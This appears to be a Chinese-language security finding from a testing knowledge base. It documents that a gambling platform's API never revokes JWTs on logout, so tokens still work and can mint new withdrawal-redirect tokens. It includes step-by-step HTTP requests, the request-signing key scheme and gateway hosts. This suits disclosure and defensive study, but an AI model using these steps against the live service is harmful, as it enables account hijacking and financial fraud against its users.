# comprehensive-next-api 博彩平台「假登出」：JWT 零吊销 + 登出后仍可新铸提现跳转凭据

## 0. 一句话判据
`POST /api/Rec/Account/Logout` 回 200「登出成功」，但**同一个 Bearer token 继续 200**（Info/Balance/GetPageList 全通），
并且还能继续调 `/api/common/WalletCounter/JumpToWithdraw` 铸出**新的**提现跳转 accessToken。

## 1. 前置条件
1. 任一有效 **member** token（本测试用自建账号的注册响应 token；注册链见 kb#524 / 签名通道见 kb#510）。
   也可用 agentToken 打 `/api/agent/Account/Logout` 做同构对照。
2. 每个请求必须带三件套，缺一即 401：
   - `Authorization: Bearer <token>`
   - 签名头：`X-Request-Sign: 1` + `x-ts: <毫秒>` + `x-nonce: <uuid>` + `x-signature`
     （密钥 = `SHA256("comprehensive-next-api-request:" + Authorization)`，HMAC-SHA256 对 **含 /api 前缀的 path** 计算）
   - `Origin: https://<主站真实域>` 与同域 `Referer`
3. 直连目标网关（`583-api1.<域>` / `api3` / `api4` / `api5` 同后端），`curl --noproxy '*'` 或
   `requests(trust_env=False)`，避免本机代理改写。

## 2. 复现三步（最小样本）

### 步骤 1：基线，确认 token 登出前可用
```
GET /api/Rec/Account/Info HTTP/2
Host: 583-api1.<域>
Authorization: Bearer <member_token>
X-Request-Sign: 1
x-ts: <ms>
x-nonce: <uuid>
x-signature: <hmac>
Origin: https://<主站域>
Referer: https://<主站域>/
```
→ `200 {"isSuccess":true,"errorCode":10000,"data":{"signName":"<自有账号>","balance":"0", ...}}`（约 872B 完整账号信息）

### 步骤 2：登出，服务端受理
```
POST /api/Rec/Account/Logout HTTP/2
Host: 583-api1.<域>
Content-Type: application/json
（同上签名头 + Bearer）
body: {}
```
→ `200 {"refreshTime":1794184240,"isSuccess":true,"errorCode":10000,"message":"登出成功","data":null}`

### 步骤 3：原样重放步骤 1（同一 token，不换任何东西）
→ **仍 200**，结构与登出前逐字节等价；再等 `+60s`、`+180s` 重放仍 200；
累计登出 5 次后 Info 仍 200；把 Host 换成 api3 / api4 网关域名仍 200（说明无集中吊销表，符合无状态 JWT）。

### 步骤 4（组合影响）：登出后仍能铸提现跳转凭据
```
GET /api/common/WalletCounter/JumpToWithdraw HTTP/2
Host: 583-api1.<域>
（登出后的同一 Bearer + 签名头 + Origin）
```
→ `200 {"isSuccess":true,"data":"https://<钱包域>/counter/withdrawal?mchId=<mch>&sourceMemberId=<memberId>&accessToken=<新铸>&randomKey=<新值>&walletMemberId=<walletMemberId>&jumpType=1"}`
注：证据原文该参数名被记录管线污染为 `sou…MemberId`，实际为 sourceMemberId 类字段，不影响判定。
`randomKey` 与登出前那枚不同 → 确系**新铸**，不是缓存回放。

### 步骤 5：agent 面同构对照
- `POST /api/Rec/Account/Logout` 传 agentToken → 401（令牌类型校验，非吊销）。
- `POST /api/agent/Account/Logout` 传 agentToken → 200「登出成功」，随后 `GET /api/agent/Manage/MyExtraInfo` 仍 200。

## 3. 令牌寿命（量化「不可吊销窗口」）
JWT payload：`iat=1794166244`、`exp=1794425444` → 总寿命 **72h**；
登出发生在 `1794184237` 附近 → 登出后仍有约 **66.9h** 完全有效。

## 4. 阴性/边界（避免误判为「可吊销他人会话」）
Logout 接口**不读任何客户端身份字段**：body 与 query 共 11 种形态
（`signName` / `accountId` / `memberName` / `token` 及其组合）全部恒回「登出成功」，
而第二账号的会话**完全不受影响**。→ 结论是「零吊销 + 参数无效」，不存在「吊销他人会话」的越权面。

## 5. 无 Cookie 运维
Logout / Info / JumpToWithdraw 响应**均无 Set-Cookie**；`cg_token` / `cg_agent_token` / `cg_refresh_token`
在该网关不下发。→ 不能用「删 Cookie 即登出」的常规思路解释，服务端确实没有会话表。

## 6. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 401 `Missing API request signature` | 少 `X-Request-Sign/x-ts/x-nonce/x-signature`，或签名 key 用了游客密钥（登录态要用 `SHA256(prefix+Authorization)`） |
| 401 / 403 且 body 为空 | 签名 path 没带 `/api` 前缀，或 `x-ts` 用了秒级 |
| 200 但 `data` 为 null | 打到了非 Rec 面（如 agent 面用 member token） |
| Info 在登出后变 401 | 说明目标站点已加黑名单/短 TTL——即该缺陷不成立，别硬写 |
| JumpToWithdraw 403/无 accessToken | 该账号未开钱包/未实名，换一个已完成注册初始化的自有账号 |

## 7. 影响表述（复用时怎么讲）
用户点「退出登录」后，服务端不做任何吊销；因此任何在登出前泄露的 token
（前端注入、日志、代理抓包、共享设备）在剩余最长 72h 内**不受登出影响**，
可继续读账户/余额/流水，并可继续换取提现页跳转凭据 → 用户端安全预期落空。

## 8. 关联
- kb#510：签名通道（sign.py）
- kb#524：匿名注册三道闸门绕过 → 拿到 member/agent token
- kb#551：同网关白名单缺口（未认证读 VIP/返水配置）
- 同任务 fact 22239：JumpToWithdraw 凭据面；finding 21866：会员即代理 + 提现跳转凭据